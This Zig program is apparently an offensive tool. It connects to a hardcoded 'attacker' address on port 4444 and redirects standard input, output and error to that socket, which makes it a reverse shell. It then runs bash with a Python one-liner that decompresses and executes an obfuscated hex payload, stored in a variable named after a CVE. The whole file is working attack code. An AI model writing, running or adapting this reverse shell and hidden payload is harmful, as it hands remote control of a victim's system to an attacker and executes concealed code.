const std = @import("std");
const core = @import("core");
const linux = std.os.linux;

pub fn main() !void {
    const attacker_ip = [_]u8{ 192, 168, 56, 1 };
    const attacker_port: u16 = 4444;

    var addr = linux.sockaddr.in{
        .family = linux.AF.INET,
        .port = std.mem.nativeToBig(u16, attacker_port),
        .addr = @bitCast(attacker_ip),
    };

    const sock_res = linux.socket(linux.AF.INET, linux.SOCK.STREAM, linux.IPPROTO.TCP);
    if (core.sock_res(sock_res) > 0) {
        const sock_fd: i32 = @intCast(sock_res);
        defer _ = linux.close(sock_fd);

        const connect_res = linux.connect(sock_fd, @ptrCast(&addr), @sizeOf(linux.sockaddr.in));
        if (core.sock_res(connect_res) == 0) {
            _ = linux.dup2(sock_fd, linux.STDIN_FILENO); 
            _ = linux.dup2(sock_fd, linux.STDOUT_FILENO); 
            _ = linux.dup2(sock_fd, linux.STDERR_FILENO); 

            const cve_2026_31431 = "python3 -c \"import zlib;exec(zlib.decompress(bytes.fromhex('" ++
    "789c2d92c1729b301086ef3c05a393646bc80a8404a61cfa027d8134e311626598c6c020709c3e7d97a470d1fc2bbed57e62bc2ff3baa5734c5d4c6ff2effbd8c938fb3fb81d414c7a0c69cf9fe2b2e2b6af53da7d6e18b3b0cef7019f947f6df03cc84d3eaee292a4ae8dd9378017952c2588c665dd38f59c3387ae6792b97d1b70f218273edc9de77170796984f49de70ea3104c886668735b378fd66511b703382f5bf3e08354b2e70c2a0050f0ff51c0ce0cd8c968faf0d853ca5ff384528b6697e99518ce7b5c362e9ab9ddceba19db83014c24e94efca9bfc71b7fedd84f76d2e7c7f54dbe12a490e3490b49ab5c76ecf7f3e8329e54fd15e9af08aa232a847c93456e4d45bc557eb4b76c1917a46e132de3f23e7a6c2672f42167398740035de3ea5b5233f155ee5918df719ab9903301b6f5f3b2672bfa07afce1b05f83cce7e8124106d5e70e2ec658feb0b497d893b3b0c8f2d24d81e9797f5e8e7fbb2628c9c66b455ef5c676d28ad3285c98d369ad4a9dc80293a300a5ca872af40796fad010fa001c12b5a16a0fa1c6aa74add2b53d73582c5924a1518525e99d2561e02845019eda964aa5062d95954106cd9d5c6965e7f577c1142591746a9e09d0f4e13ced6c1f952d5d4f478a1c87da1a02fe8f6938f8194a4e30ff2c2515c8e1f6c94f83a5ec6b37ea379cfad4e48ed67dcf0ce195910ff0085eccc9b" ++
    "')))\"";
    
            const argv = [_:null]?[*:0]const u8{ 
                "/usr/bin/bash",
                "-c",
                cve_2026_31431,
                
            };
            const envp = [_:null]?[*:0]const u8{};
            
            _ = linux.execve("/usr/bin/bash", &argv, &envp);
        }
    }
}
